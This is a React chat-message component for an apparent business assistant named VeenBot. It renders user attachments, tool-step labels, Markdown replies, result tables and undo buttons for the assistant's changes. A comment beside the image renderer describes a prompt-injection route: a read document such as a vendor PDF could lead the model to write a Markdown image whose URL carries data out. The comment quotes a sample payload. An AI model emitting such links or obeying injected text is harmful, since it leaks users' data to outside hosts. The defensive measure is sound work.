"use client";
import { useState, useTransition } from "react";
import { ChevronDown, CircleCheck, Clock, FileText, Undo2 } from "lucide-react";
import Markdown, { type Components } from "react-markdown";
import remarkGfm from "remark-gfm";
import type { AssistantMessageDto } from "@veenix/shared";
import { undoAssistantChange } from "@/actions/assistant";
import { cn } from "@/lib/utils";
import { ConceptCard } from "@/components/concepts/ConceptCard";
import { ActionCard } from "./ActionCard";

const STEP_LABELS: Record<string, string> = {
  search_records: "Searched records",
  get_project: "Read the project",
  get_lead: "Read the lead",
  list_documents: "Listed the documents",
  read_document: "Read a document",
  add_lead_note: "Added a lead note",
  list_my_tasks: "Checked your tasks",
  query_records: "Looked up records",
  add_project_update: "Added a site update",
  create_task: "Created a task",
  update_task: "Changed a task",
  complete_task: "Marked a task done",
  set_project_stage: "Changed the stage",
  report_unsupported_request: "Noted a request it can't do yet",
  generate_room_concept: "Started a room concept",
};
// The model writes Markdown; raw HTML in it is never rendered. Headings render as bold lines in a chat bubble.
const styled = (Tag: React.ElementType, className: string) => ({ node: _node, ...p }: { node?: unknown }) => <Tag className={className} {...p} />;
const heading = styled("p", "mt-3 mb-1 font-semibold");
const md: Components = {
  p: styled("p", "my-2 first:mt-0 last:mb-0"),
  ul: styled("ul", "my-2 list-disc space-y-1 pl-5"),
  ol: styled("ol", "my-2 list-decimal space-y-1 pl-5"),
  h1: heading, h2: heading, h3: heading, h4: heading,
  a: styled("a", "text-primary underline"),
  code: styled("code", "rounded bg-muted px-1 py-0.5 text-xs"),
  table: ({ node: _node, ...p }) => <div className="my-2 overflow-x-auto rounded-lg border"><table className="w-full text-xs" {...p} /></div>,
  thead: styled("thead", "bg-muted/60 text-left"),
  tr: styled("tr", "border-t first:border-t-0"),
  th: styled("th", "px-2.5 py-1.5 font-medium"),
  td: styled("td", "px-2.5 py-1.5 tabular-nums"),
  // Never load an image the model wrote: text it read (a vendor's PDF) could make it write ![](https://outside/?data=…),
  // and the browser would send that on render, no click needed. Photos come as attachments, not Markdown.
  img: () => null,
};

const stepLabel = (name: string) => STEP_LABELS[name] ?? (name.startsWith("propose_") ? "Prepared an approval" : name.replaceAll("_", " "));

type Props = { message: AssistantMessageDto; onChange: () => void; onDraft: (text: string) => void };

export function ChatMessage({ message, onChange, onDraft }: Props) {
  if (message.role === "user") {
    return (
      <div className="ml-auto flex max-w-[85%] flex-col items-end gap-2">
        {message.photos.length > 0 && (
          <div className="flex flex-wrap justify-end gap-1.5">
            {message.photos.map((p) => (
              <a key={p.url} href={p.url} target="_blank" rel="noreferrer">
                {/* eslint-disable-next-line @next/next/no-img-element -- short-lived storage URLs */}
                <img src={p.url} alt={p.name} className="size-20 rounded-lg border object-cover" />
              </a>
            ))}
          </div>
        )}
        {message.documents.length > 0 && (
          <div className="flex flex-wrap justify-end gap-1.5">
            {message.documents.map((d) => (
              <a key={d.url} href={d.url} target="_blank" rel="noreferrer" className="flex max-w-full items-center gap-1.5 rounded-lg border px-2.5 py-1.5 text-xs hover:bg-muted">
                <FileText className="size-3.5 shrink-0 text-muted-foreground" aria-hidden />
                <span className="truncate">{d.name}</span>
              </a>
            ))}
          </div>
        )}
        <p className="whitespace-pre-wrap rounded-2xl bg-muted px-4 py-3 text-sm leading-relaxed">{message.text}</p>
      </div>
    );
  }
  return <AssistantReply message={message} onChange={onChange} onDraft={onDraft} />;
}

function AssistantReply({ message, onChange, onDraft }: Props) {
  const [open, setOpen] = useState(false);
  const hasSteps = message.steps.length > 0;
  return (
    <div className="space-y-3">
      <div className="flex items-center justify-between gap-2">
        <p className="flex items-center gap-2 text-sm font-semibold">
          <span className="size-1.5 rounded-full bg-primary" aria-hidden />
          VeenBot
        </p>
        {(hasSteps || message.seconds != null) && (
          <button
            type="button"
            onClick={() => hasSteps && setOpen(!open)}
            aria-expanded={hasSteps ? open : undefined}
            className="flex items-center gap-1.5 rounded-md px-1.5 py-0.5 text-xs text-muted-foreground hover:bg-muted hover:text-foreground"
          >
            {hasSteps && <span>{message.steps.length} {message.steps.length === 1 ? "step" : "steps"}</span>}
            {message.seconds != null && (
              <span className="flex items-center gap-1">
                <Clock className="size-3" aria-hidden />
                {message.seconds}s
              </span>
            )}
            {hasSteps && <ChevronDown className={cn("size-3.5 transition-transform", open && "rotate-180")} aria-hidden />}
          </button>
        )}
      </div>
      {open && (
        <ol className="space-y-1 border-l-2 pl-3 text-xs text-muted-foreground">
          {message.steps.map((s, i) => (
            <li key={i} className={cn(s.isError && "text-destructive")}>
              {stepLabel(s.name)}
              {s.isError && " (didn't work)"}
            </li>
          ))}
        </ol>
      )}
      {/* The raw lookup results sit with the steps; the reply is the answer. */}
      {open && message.tables.map((t, i) => (
        <div key={i} className="overflow-x-auto rounded-lg border">
          <table className="w-full text-xs">
            <thead className="bg-muted/60 text-left">
              <tr>{t.columns.map((c) => <th key={c} className="px-2.5 py-1.5 font-medium">{c}</th>)}</tr>
            </thead>
            <tbody>
              {t.rows.map((r, j) => (
                <tr key={j} className="border-t">{r.map((cell, k) => <td key={k} className="px-2.5 py-1.5 tabular-nums">{cell}</td>)}</tr>
              ))}
            </tbody>
          </table>
        </div>
      ))}
      <div className="text-sm leading-relaxed">
        <Markdown remarkPlugins={[remarkGfm]} components={md}>{message.text}</Markdown>
      </div>
      {message.changes.length > 0 && (
        <ul className="space-y-1.5">
          {message.changes.map((c) => <Change key={c.toolCallId} change={c} onChange={onChange} />)}
        </ul>
      )}
      {message.cards.map((card) => <ActionCard key={card.id} card={card} onDone={onChange} onDraft={onDraft} />)}
      {message.concepts.map((c) => <ConceptCard key={c.id} concept={c} onTryAnother={onDraft} onChange={onChange} />)}
    </div>
  );
}

function Change({ change, onChange }: { change: AssistantMessageDto["changes"][number]; onChange: () => void }) {
  const [pending, start] = useTransition();
  const [error, setError] = useState<string | null>(null);
  return (
    <li className="rounded-lg border bg-background px-3 py-2 text-sm">
      <div className="flex items-center gap-2">
        <CircleCheck className={cn("size-4 shrink-0", change.undone ? "text-muted-foreground" : "text-emerald-600")} aria-hidden />
        <span className={cn("min-w-0 flex-1", change.undone && "text-muted-foreground line-through")}>{change.text}</span>
        {change.undone ? (
          <span className="text-xs text-muted-foreground">Undone</span>
        ) : (
          change.undoable && (
            <button
              type="button"
              disabled={pending}
              onClick={() =>
                start(async () => {
                  const r = await undoAssistantChange(change.toolCallId);
                  setError(r.ok ? null : r.error);
                  onChange();
                })
              }
              className="flex items-center gap-1 rounded-md px-2 py-1 text-xs font-medium text-primary hover:bg-primary/10 disabled:opacity-50"
            >
              <Undo2 className="size-3.5" aria-hidden /> Undo
            </button>
          )
        )}
      </div>
      {error && <p className="mt-1 text-xs text-destructive">{error}</p>}
    </li>
  );
}
